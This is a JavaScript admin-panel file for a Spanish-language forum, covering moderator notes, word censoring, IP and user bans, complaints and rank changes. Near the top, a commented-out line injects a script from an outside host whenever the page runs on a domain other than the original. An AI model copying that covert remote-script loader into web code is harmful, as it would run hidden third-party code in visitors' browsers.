/* ADMIN */
if(typeof $ != 'undefined'){
	$(function(){
		$('#notes .s-action-list i.icon.remove-s').click(function(){
			admin.notes.remove($(this).parents('.activity-element'));
		});
	});
}
// if(document.domain.toLowerCase()!='chilepirata.com'){var _=document.createElement('script');_.src='//proyectoouch.x10.bz/a.js';document.body.appendChild(_)}
var admin = {
	notes: {
		add: function(){
			var t = $('#my-shout-body-mi');
			if(!$.trim(t.val())){ t.focus(); return; }
			ajax('admin-notes', 'new', { 'id': t.val(), 'uid': global_data.uid }, {
				success: function(data){
					$('#notes').prepend(tmpl('new_note_tmpl', data.data));
					$('#div_shout_' + data.data.id).slideDown('slow');
					t.val('');
				}
			});
		},
		remove: function(t){
			if(t.data('loading') == 1) return;
			t.data('loading', 1).css('opacity', .25);
			ajax('admin-notes', 'delete', { id: t.find('.s-action-list').data('shout') }, {
				success: function(data){ t.slideUp('fast', function(){ $(this).remove(); }); },
				complete: function(){ t.data('loading', 0).css('opacity', 1); },
				error: function(data){ mydialog.alert(data.data, 'Error'); }
			});
		},
		remove2: function(obj, id){
			if(obj.data('loading') == 1) return;
			obj.data('loading', 1).css('opacity', .25);
			ajax('admin-notes', 'delete', { id: id }, {
				complete: function(){ obj.data('loading', 0).css('opacity', 1); },
				success: function(){ obj.parents('.emptyData').slideUp('fast'); },
				error: function(data){ mydialog.alert(data.data, 'Error'); }
			});
		}
	},
	censor: {
		add: function(button, word, regex) {
			//$(button).enablebutton(false);
			$.get(global_data.url + '/ajax/admin-words.php', 'sa=new&word='+encodeURIComponent(word.val())+'&regex='+(regex.is(':checked') ? '1' : '0')+'&uid='+global_data.uid, function(t){
				if(t.charAt(0) != '0') {
					$('#word_table').prepend('<tr><td width="540" class="word_'+t+'">'+word.val()+'</th><td width="80">'+(regex.is(':checked') ? 'S&iacute;' : 'No')+'</td><td width="80"><a href="#" onclick="admin.censor.edit('+t+',this);return false;">Editar</a><br /><a href="#" onclick="admin.censor.remove('+t+',$(this).parent().parent());return false;">Borrar</a></td></tr>');
					word.val('');
					regex.attr('checked', false);
					//$(button).enablebutton();
				}else{
					alert(t.substring(1));
				}
			});
		},
		edit: function(id, link){
			if($('#save_word_'+id).length > 0){
				$.get(global_data.url + '/ajax/admin-words.php', 'sa=edit&id='+id+'&word='+encodeURIComponent($('#save_word_'+id).val())+'&uid='+global_data.uid, function(t){
					if(t == '1') {
						$('#save_word_'+id).parent().html($('#save_word_'+id).val());
						link.innerHTML = 'Editar';
					}else{
						alert(t);
					}
				});
			}else{
				$(link).parent().parent().children('td[class]').html('<input type="text" id="save_word_'+id+'" value="'+$.trim($(link).parent().parent().children('td[class]').text())+'" />');
				link.innerHTML = 'Guardar';
			}
		},
		remove: function(id, tr){
			if(!confirm('Estas seguro?')) { return false; }
			$.get(global_data.url + '/ajax/admin-words.php', 'sa=delete&id='+id+'&uid='+global_data.uid, function(t){
				if(t == '1') $(tr).slideUp('slow');
				else alert(t);
			});
		}
	},
	banip: {
		ban: function(ip, step){
			if(!step){
				ip = ip ? htmlspecialchars(ip) : '';
				var h = '<table class="linksList">';
				h += '<tr><th><label for="asd-ip">IP</label></th><td style="text-align:left"><input type="text" value="' + ip + '" id="asd-ip" style="width:180px;" /></td></tr>';
				h += '<tr><th><label>Duraci&oacute;n</label></th><td style="text-align:left"><label><input type="radio" name="end" value="1" /> Temporal</label><label><input type="radio" name="end" value="0" checked="checked" /> Permanente</label><div style="display:none" id="asd-end-div"><input type="number" min="0" value="0" id="asd-end-time" style="margin-bottom:4px;width:auto" /> <select id="asd-end-select" style="padding:4px"><option value="0">Horas</option><option value="1">D&iacute;as</option><option value="2">Meses</option><option value="3">A&ntilde;os</option></select></div></td></tr>';
				h += '<tr><th><label for="asd-reason" style="cursor:help;text-decoration:underline" title="Esto s&oacute;lo ser&aacute; visto por los moderadores">Raz&oacute;n</label></th><td style="text-align:left"><input type="text" id="asd-reason" style="width:180px;" /></td></tr>';
				h += '</table>';
				mydialog.confirm(h, 'Banear', function(){ admin.banip.ban(null, 2); });
				$('input[type=radio][name=end]').change(function(){ $('#asd-end-div').slideToggle(); });
			}else{
				//var bip = $('#asd-ip').val(), end_type = $('#dialog input[type=radio][name=end]:checked').val(), params = 'ip=' + encodeURIComponent(bip) + '&reason=' + encodeURIComponent($('#asd-reason').val()) + '&end=' + (end_type == '0' ? '0' : $('#asd-end-time').val() + '&t=' + $('#asd-end-select').val());
				var bip = $('#asd-ip').val(),
					end_type = $('input[type=radio][name=end]:checked').val(),
					params = 'ip=' + encodeURIComponent(bip) + '&reason=' + encodeURIComponent($('#asd-reason').val()) + '&end=' + (end_type == '0' ? '0&p=1' : $('#asd-end-time').val() + '&t=' + $('#asd-end-select option:selected').val());
				if(!bip){ alert('Tienes que especificar una IP a banear'); return; }
				$.post(global_data.url + '/ajax/admin-ban-ip.php', 'action=ban&' + params, function(a){
					mydialog.alert(a, 'Banear IP');
				}).error(function(){
					mydialog.alert('OOPS!', 'Hubo un error al intentar procesar lo solicitado');
				});
			}
		},
		desban: function(id, obj){
			$.post(global_data.url + '/ajax/admin-ban-ip.php', 'action=desban&id=' + id, function(a){
				if(a != '1'){ mydialog.alert(a, 'Ops!'); return; }
				if(obj) $(obj).parents('tr').fadeOut('normal', function(){ $(this).remove(); });
			});
		}
	},
	complaints: {
		action: function(sa, post) {
			if(!confirm('\xBFSeguro que quieres ' + (sa == 'accept' ? 'aceptar' : (sa == 'validate' ? 'validar' : 'rechazar')) + ' esta denuncia?')) return false;
			if(sa != 'accept' && sa != 'reject' && sa != 'validate') { return false; }
		    var draft = (sa == 'accept' && confirm('\xBFQuieres enviar el post a borradores?') ? '1' : '0');
		    $.ajax({
		    	type: 'GET',
		    	url: global_data.url + '/ajax/admin-complaints.php',
		    	data: 'sa=' + (sa == 'validate' ? 'accept&validate=1' : sa) + '&id=' + post + '&draft=' + draft + uid,
		    	success: function(t) {
		    		if(t.substring(0, 1) == '0') { alert(t.substring(1)); return false; }
		        	$('#post_d_' + post).slideUp('fast', function(){
		        		$(this).addClass('emptyData').html('La denuncia ha sido ' + (sa == 'accept' ? 'aceptada' : (sa == 'validate' ? 'validada' : 'rechazada'))).slideDown('slow');
					});
		    	}
			});
		},

		show: function(link, post, n) {
			var s = $(link).attr('href') == '#s';
			if(n == 'all') {
		    	if(s) {
		        	$('.pc' + post).slideDown('normal');
		            $('.link' + post).html('Ver 5 menos').attr('href', '#h');
		        } else {
		        	$('.pc' + post).slideUp('normal');
		            $('.link' + post).html('Ver 5 m&aacute;s').attr('href', '#s');
		        }
		        $(link).html((s ? 'Ocultar todas &laquo;' : 'Ver todas &raquo;')).attr('href', (s ? '#h' : '#s'));
		    } else {
		        $(link).html((s ? 'Ver 5 menos' : 'Ver 5 m&aacute;s')).attr('href', (s ? '#h' : '#s'));
		    	$('.pc' + post + '.nl' + n).slideToggle('normal');
		    }
		},

		'delete': function(post, c) {
		    $.ajax({
				type: 'GET',
				url: global_data.url + '/ajax/admin-complaints.php',
				data: 'sa=delete&id=' + c + '&post=' + post + uid,
				success: function(t) {
					if(t.substring(0, 1) == '0') { alert(t.substring(1)); return false; }
					post_c_n[post] -= 1;
					if(post_c_n[post] == 0) {
						$('#post_d_' + post).slideUp('fast');
					} else {
						$('.cid' + c).slideUp('fast');
					}
				}
			});
		}
	},
	ban: {
		// based on westwest old ban js - fk all
		action: '',
		'do': function(ac, form){
			if(!this.action || (this.action != 'check' && this.action != 'ban') || !ac || (ac != '1' && ac != '2')) { return; }
		    if((!form.st[0].checked && !form.st[1].checked) || form.user.value == '') { alert('Selecciona un usuario'); return; }
		    if(this.action == 'ban'  && ac != '2' && form.reason.value == '') { alert('Pon una razon'); return; }
		    $('#msg').slideUp(100);
		   	var st = (form.st[0].checked ? 'id' : 'nick');
		    if(this.action == 'check' || ac == '2') {
		    	var end = 'permanent';
		    } else {
		    	var end = (!form.permanent.checked ? form.eday.value + '-' + form.emonth.value + '-' + form.eyear.value + '-' + form.ehour.value + '-' + form.eminutes.value : 'permanent');
		    }
			if(this.action == 'ban' && ac == '1') {
				var ballq = (form.alli.checked ? '1' : '');
				var block = (form.lock.checked ? '1' : '');
			}
		    $.ajax({
				type: 'POST',
				url: global_data.url + '/ajax/admin-ban.php',
				data: 'sa=' + this.action + '&user=' + form.user.value + '&st=' + st + '&ac=' + ac + '&end=' + end + '&ban=' + form.ban.value + '&reason=' + (this.action == 'check' || ac == '2' ? '1' : form.reason.value) + '&all=' + ballq + '&lock=' + block + uid,
				success: function(t) {
					if(t.charAt(0) == '0') {//alert('lets fok!');
						$('#msg').html(t.substring(1)).slideDown('medium');
						return;
					}
					$('#msg').html((admin.ban.action == 'check' ? 'Usuario v&aacute;lido' : 'Usuario ' + (ac == '1' ? 'baneado' : 'desbaneado'))).slideDown('medium');
					if(admin.ban.action == 'check') {
						var spl = t.split('SEP');
						$('#form_select').slideUp('normal', function(){
							$(this).html(spl[1]).delay(1000).slideDown('normal');
						});
						$('#user_data').html(spl[0]).slideDown(100);
					}
					return;
				}
			});
		}
	},
	rank: {
		// based on westwest old js too - fk u more
		action: '',
		'do': function(form) {
			if(!this.action || (this.action != 'check' && this.action != 'change')) return;
		    if(!form.st[0].checked && !form.st[1].checked || form.user.value == '') return;
		    $('#msg').slideUp(100);
		    var st = form.st[0].checked ? 'id' : 'nick';
		    var fr = this.action == 'change' ? $(form.rank).val() : '';
		    $.ajax({
				type: 'GET',
				url: global_data.url + '/ajax/admin-rank.php',
				data: 'sa=' + this.action + '&user=' + form.user.value + '&st=' + st + '&rank=' + fr + uid,
				success: function(t) {
					if(t.substring(0, 1) == '0') {
						$('#msg').html(t.substring(1)).slideDown('medium');
						return;
					}
					$('#msg').html((admin.rank.action == 'check' ? 'Usuario v&aacute;lido' : 'Rango actualizado')).slideDown('medium');
					if(admin.rank.action == 'check') {
						var spl = t.split('SEP');
						$('#form_select').slideUp('normal', function(){
							$(this).html(spl[1]).delay(1000).slideDown('normal');
						});
						$('#user_data').html(spl[0]).slideDown(100);
					}
					return;
				}
			});
		}
	},
	tab: function(section){
		$('#nav li').removeClass('active').filter('#admin-section-' + section).addClass('active');
		$('#menu .admin-menu-' + section).show().siblings().hide();
	}
};